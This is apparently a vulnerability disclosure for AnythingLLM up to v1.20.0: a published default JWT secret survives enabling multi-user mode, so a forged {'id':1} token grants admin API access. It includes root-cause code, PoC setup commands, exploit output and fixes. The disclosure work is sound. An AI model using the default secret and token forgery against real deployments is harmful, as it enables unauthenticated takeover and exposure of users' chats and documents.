# AnythingLLM deployments that keep the published default `JWT_SECRET` allow a forged admin JWT in multi-user mode

## Summary

AnythingLLM v1.20.0 (and every release tag checked back to v1.0.0) publishes the placeholder `JWT_SECRET="my-random-string-for-seeding"` as an uncommented value in `server/.env.example:2` and inlines the same value in the official Kubernetes manifest (`cloud-deployments/k8/manifest.yaml:157-158`). The documented bare-metal procedure copies the example file verbatim (`BARE_METAL.md:26`). When multi-user mode is enabled through the onboarding "My Team" path, `POST /api/system/enable-multi-user` keeps an existing `JWT_SECRET` and only generates one when the variable is empty (`server/endpoints/system.js:704-710`), so the published value remains in force. Multi-user request validation trusts any HS256 token signed with that secret and loads the user by the `id` claim without a further credential check (`server/utils/middleware/validatedRequest.js:65-103`); the first user created in multi-user mode is the administrator and receives `id=1`. An unauthenticated remote attacker who can reach such an instance can therefore mint `{"id":1}` and call admin-only APIs. The chain was reproduced end-to-end on a real v1.20.0 server with SQLite: `GET /api/admin/users` returned 200 with the admin record, while a wrong-secret token and no token returned 401. This is an authentication bypass with full administrative takeover; it is not remote code execution.

## Affected versions

- Product: AnythingLLM (Mintplex-Labs/anything-llm), server component `anything-llm-server` (Node/Express).
- Vulnerable: all release tags from v1.0.0 through v1.20.0 (the placeholder was verified at both ends); latest release at report time is v1.20.0, commit `160afa0`.
- Patched: none.
- Not affected: the official Docker image. `docker/.env.example:7` has `JWT_SECRET` commented out, and `docker/Dockerfile:53` copies that file to `/app/server/.env`, so enabling multi-user generates a random secret. The official Helm chart does not carry the value either.
- Affected deployment paths: bare-metal installations that follow `BARE_METAL.md:26` (`cp server/.env.example server/.env`), and the official Kubernetes manifest at `cloud-deployments/k8/manifest.yaml:157-158`, which sets `value: "my-random-string-for-seeding"` in the same Pod as `NODE_ENV=production` (`:161`).

## Severity

`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` — 9.8 (Critical), for the official Kubernetes manifest and deployments that use the documented configuration as-is.

- CWE-798: Use of Hard-coded Credentials
- CWE-321: Use of Hard-coded Cryptographic Key
- CWE-287: Improper Authentication

If a reviewer treats "the operator is expected to replace the placeholder" as an unmitigated precondition and sets `AC:H`, the same vector scores 7.5. The 9.8 rating follows the precedent of CVE-2020-11710 / GHSA-5rc2-w7v5-6rgm, where an insecure default in an official deployment template was rated 9.8.

## Root cause

1. The secret is published as an active default:

```
server/.env.example:2
JWT_SECRET="my-random-string-for-seeding" # Please generate random string at least 12 chars long.
```

```
cloud-deployments/k8/manifest.yaml:157-158
- name: JWT_SECRET
  value: "my-random-string-for-seeding" # Please generate random string at least 12 chars long.
```

`BARE_METAL.md:26` instructs `cp server/.env.example server/.env`; `package.json:25` (`setup:envs`) also copies the file to `server/.env.development` for `yarn setup`.

2. Enabling multi-user does not rotate an existing secret:

```
server/endpoints/system.js:704-710
await updateENV(
  {
    JWTSecret: process.env.JWT_SECRET || v4(),
  },
  true
);
```

Only the single-user password path rotates it, at `server/endpoints/system.js:649-654`:

```
const update = await updateENV(
  {
    AuthToken: newPassword,
    JWTSecret: v4(),
  },
  true
);
```

The onboarding "My Team" step calls `enable-multi-user` directly (`frontend/src/pages/OnboardingFlow/Steps/UserSetup/index.jsx:260`), so a deployment that does not first set a single-user password keeps the published value.

3. The first multi-user user is the administrator with `id=1`:

```
server/endpoints/system.js:679-682
const { user, error } = await User.create({
  username,
  password: hashedPassword,
  role: ROLES.admin,
});
```

```
server/prisma/schema.prisma:62
id  Int  @id @default(autoincrement())
```

4. Tokens are verified with the same secret and accepted by user id alone:

```
server/utils/http/index.js:60-65
function decodeJWT(jwtToken) {
  try {
    return JWT.verify(jwtToken, process.env.JWT_SECRET);
  } catch {}
  return { p: null, id: null, username: null };
}
```

```
server/utils/middleware/validatedRequest.js:65-103
const valid = decodeJWT(token);
...
const user = await User.get({ id: valid.id });
...
response.locals.user = user;
```

Admin routes then check only the role of that loaded user; for `id=1` the role is `admin`, so `strictMultiUserRoleValid([ROLES.admin, ROLES.manager])` passes (`server/endpoints/admin.js:39-42`).

## Reachability / Authentication

- The server listens on all interfaces by default: `server/index.js:198` boots `bootHTTP(app, process.env.SERVER_PORT || 3001)`, and the underlying `app.listen(port, ...)` does not pass a host. The documented Docker Compose publishes `3001:3001`, and the Kubernetes Service maps 3301 to 3001.
- `/api/admin/users` is reachable over the network without any credential. The attacker needs only to know (or guess) that the instance was deployed with the published placeholder and has multi-user mode enabled; the default value is public in the repository.
- Preconditions, all satisfied by the documented deployment: (a) bare-metal install following `BARE_METAL.md` or the official k8 manifest, with `JWT_SECRET` unchanged; (b) multi-user mode enabled through the onboarding "My Team" path rather than after setting a single-user password; (c) the attacker can reach the HTTP port.
- Reverse control: if the administrator sets a single-user password first, `system.js:649-654` rotates the secret and the forged default-secret token is rejected.

## Proof of concept

Environment used: Windows 11, Node 22.23.2, SQLite, AnythingLLM v1.20.0 at commit `160afa0`.

Set up a real server with the published default configuration (administrator side):

```
git clone --depth 1 --branch v1.20.0 https://github.com/Mintplex-Labs/anything-llm
cd anything-llm/server
npm install --ignore-scripts --legacy-peer-deps
npm install zod@3.25.76          # @modelcontextprotocol/sdk requires zod/v3
npx prisma generate
npx prisma db push
cp .env.example .env             # keeps JWT_SECRET="my-random-string-for-seeding"
printf '\nSERVER_PORT=3999\nSTORAGE_DIR=D:/anythingllm-storage\nDISABLE_TELEMETRY=true\n' >> .env
node index.js                    # "Primary server in HTTP mode listening on port 3999"
```

Enable multi-user through the same route the onboarding UI uses (administrator action, no password was set beforehand):

```
POST /api/system/enable-multi-user
{"username":"admin","password":"Passw0rd!123"}
=> HTTP 200 {"success":true,"error":null}

GET /api/system/multi-user-mode
=> {"multiUserMode":true}
```

The server keeps the published secret and writes it back to `server/.env`:

```
# Auto-dump ENV from system call on 15:28:57 GMT+0800
JWT_SECRET='my-random-string-for-seeding'
```

The first user is the admin with `id=1`:

```
sqlite> select id, username, role from users;
1|admin|admin
```

Attacker side, with no credentials and no interaction with the server beyond HTTP (`poc/exp.py`):

```
python exp.py --target http://127.0.0.1:3999
```

```
[+] forged token payload: {"id": 1}
[+] GET /api/admin/users with published default secret
    HTTP 200
    {"users":[{"id":1,"username":"admin","pfpFilename":null,"role":"admin","suspended":0,...}]}
[+] control: wrong secret
    HTTP 401 {"error":"Invalid auth token."}
[+] control: no token
    HTTP 401 {"error":"No auth token found."}
```

Raw response captured during the run:

```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 231

{"users":[{"id":1,"username":"admin","pfpFilename":null,"role":"admin","suspended":0,"seen_recovery_codes":false,"createdAt":"2026-12-04T07:28:57.852Z","lastUpdatedAt":"2026-12-04T07:28:57.852Z","dailyMessageLimit":null,"bio":""}]}
```

Reverse control on a fresh database: set a single-user password first (which rotates `JWT_SECRET` to a random UUID), then enable multi-user. The same `{"id":1}` token signed with the published default now fails, while a token signed with the rotated secret succeeds:

```
GET /api/admin/users  default-secret {id:1}   => HTTP 401 {"error":"Invalid auth token."}
GET /api/admin/users  rotated-secret {id:1}   => HTTP 200 {"users":[{"id":1,"username":"ctrladmin","role":"admin",...}]}
```

## Impact

- Unauthenticated network attacker obtains administrator rights on a multi-user instance: enumeration and management of users, access to all workspaces, documents and chat history, modification of system settings, and configuration of agents/API keys that the deployment has enabled.
- The attacker never needs a password, an API key, or a user account; the only input is the public default secret and the predictable first-user id.
- Not remote code execution: the vulnerability grants administrative API access only. It does not by itself execute commands on the host.
- Not applicable to the official Docker image (random secret generated) and not applicable when a single-user password is set before enabling multi-user (secret rotated).

## Fix

- In `server/endpoints/system.js:704-710`, always generate `JWTSecret: v4()` when enabling multi-user, or at minimum rotate whenever the current value equals the published placeholder.
- Refuse to start (or refuse to enable multi-user) while `JWT_SECRET` is the placeholder `my-random-string-for-seeding`, empty, or shorter than 12 characters.
- Remove the active value from `server/.env.example` and from `cloud-deployments/k8/manifest.yaml`; require a generated secret in the manifest, for example through a Kubernetes Secret or an init step.
- Add a startup warning/telemetry-independent check for default `SIG_KEY`/`SIG_SALT` values with the same treatment.

## References

- AnythingLLM repository: https://github.com/Mintplex-Labs/anything-llm
- Affected default: https://github.com/Mintplex-Labs/anything-llm/blob/v1.20.0/server/.env.example#L2
- Official k8 manifest: https://github.com/Mintplex-Labs/anything-llm/blob/v1.20.0/cloud-deployments/k8/manifest.yaml#L157-L158
- Bare-metal installation guide: https://github.com/Mintplex-Labs/anything-llm/blob/v1.20.0/BARE_METAL.md#L26
- Enabling multi-user: https://github.com/Mintplex-Labs/anything-llm/blob/v1.20.0/server/endpoints/system.js#L704-L710
- Token validation: https://github.com/Mintplex-Labs/anything-llm/blob/v1.20.0/server/utils/middleware/validatedRequest.js#L65-L103
- Precedent for insecure defaults in official deployment templates: https://github.com/advisories/GHSA-5rc2-w7v5-6rgm (CVE-2020-11710)
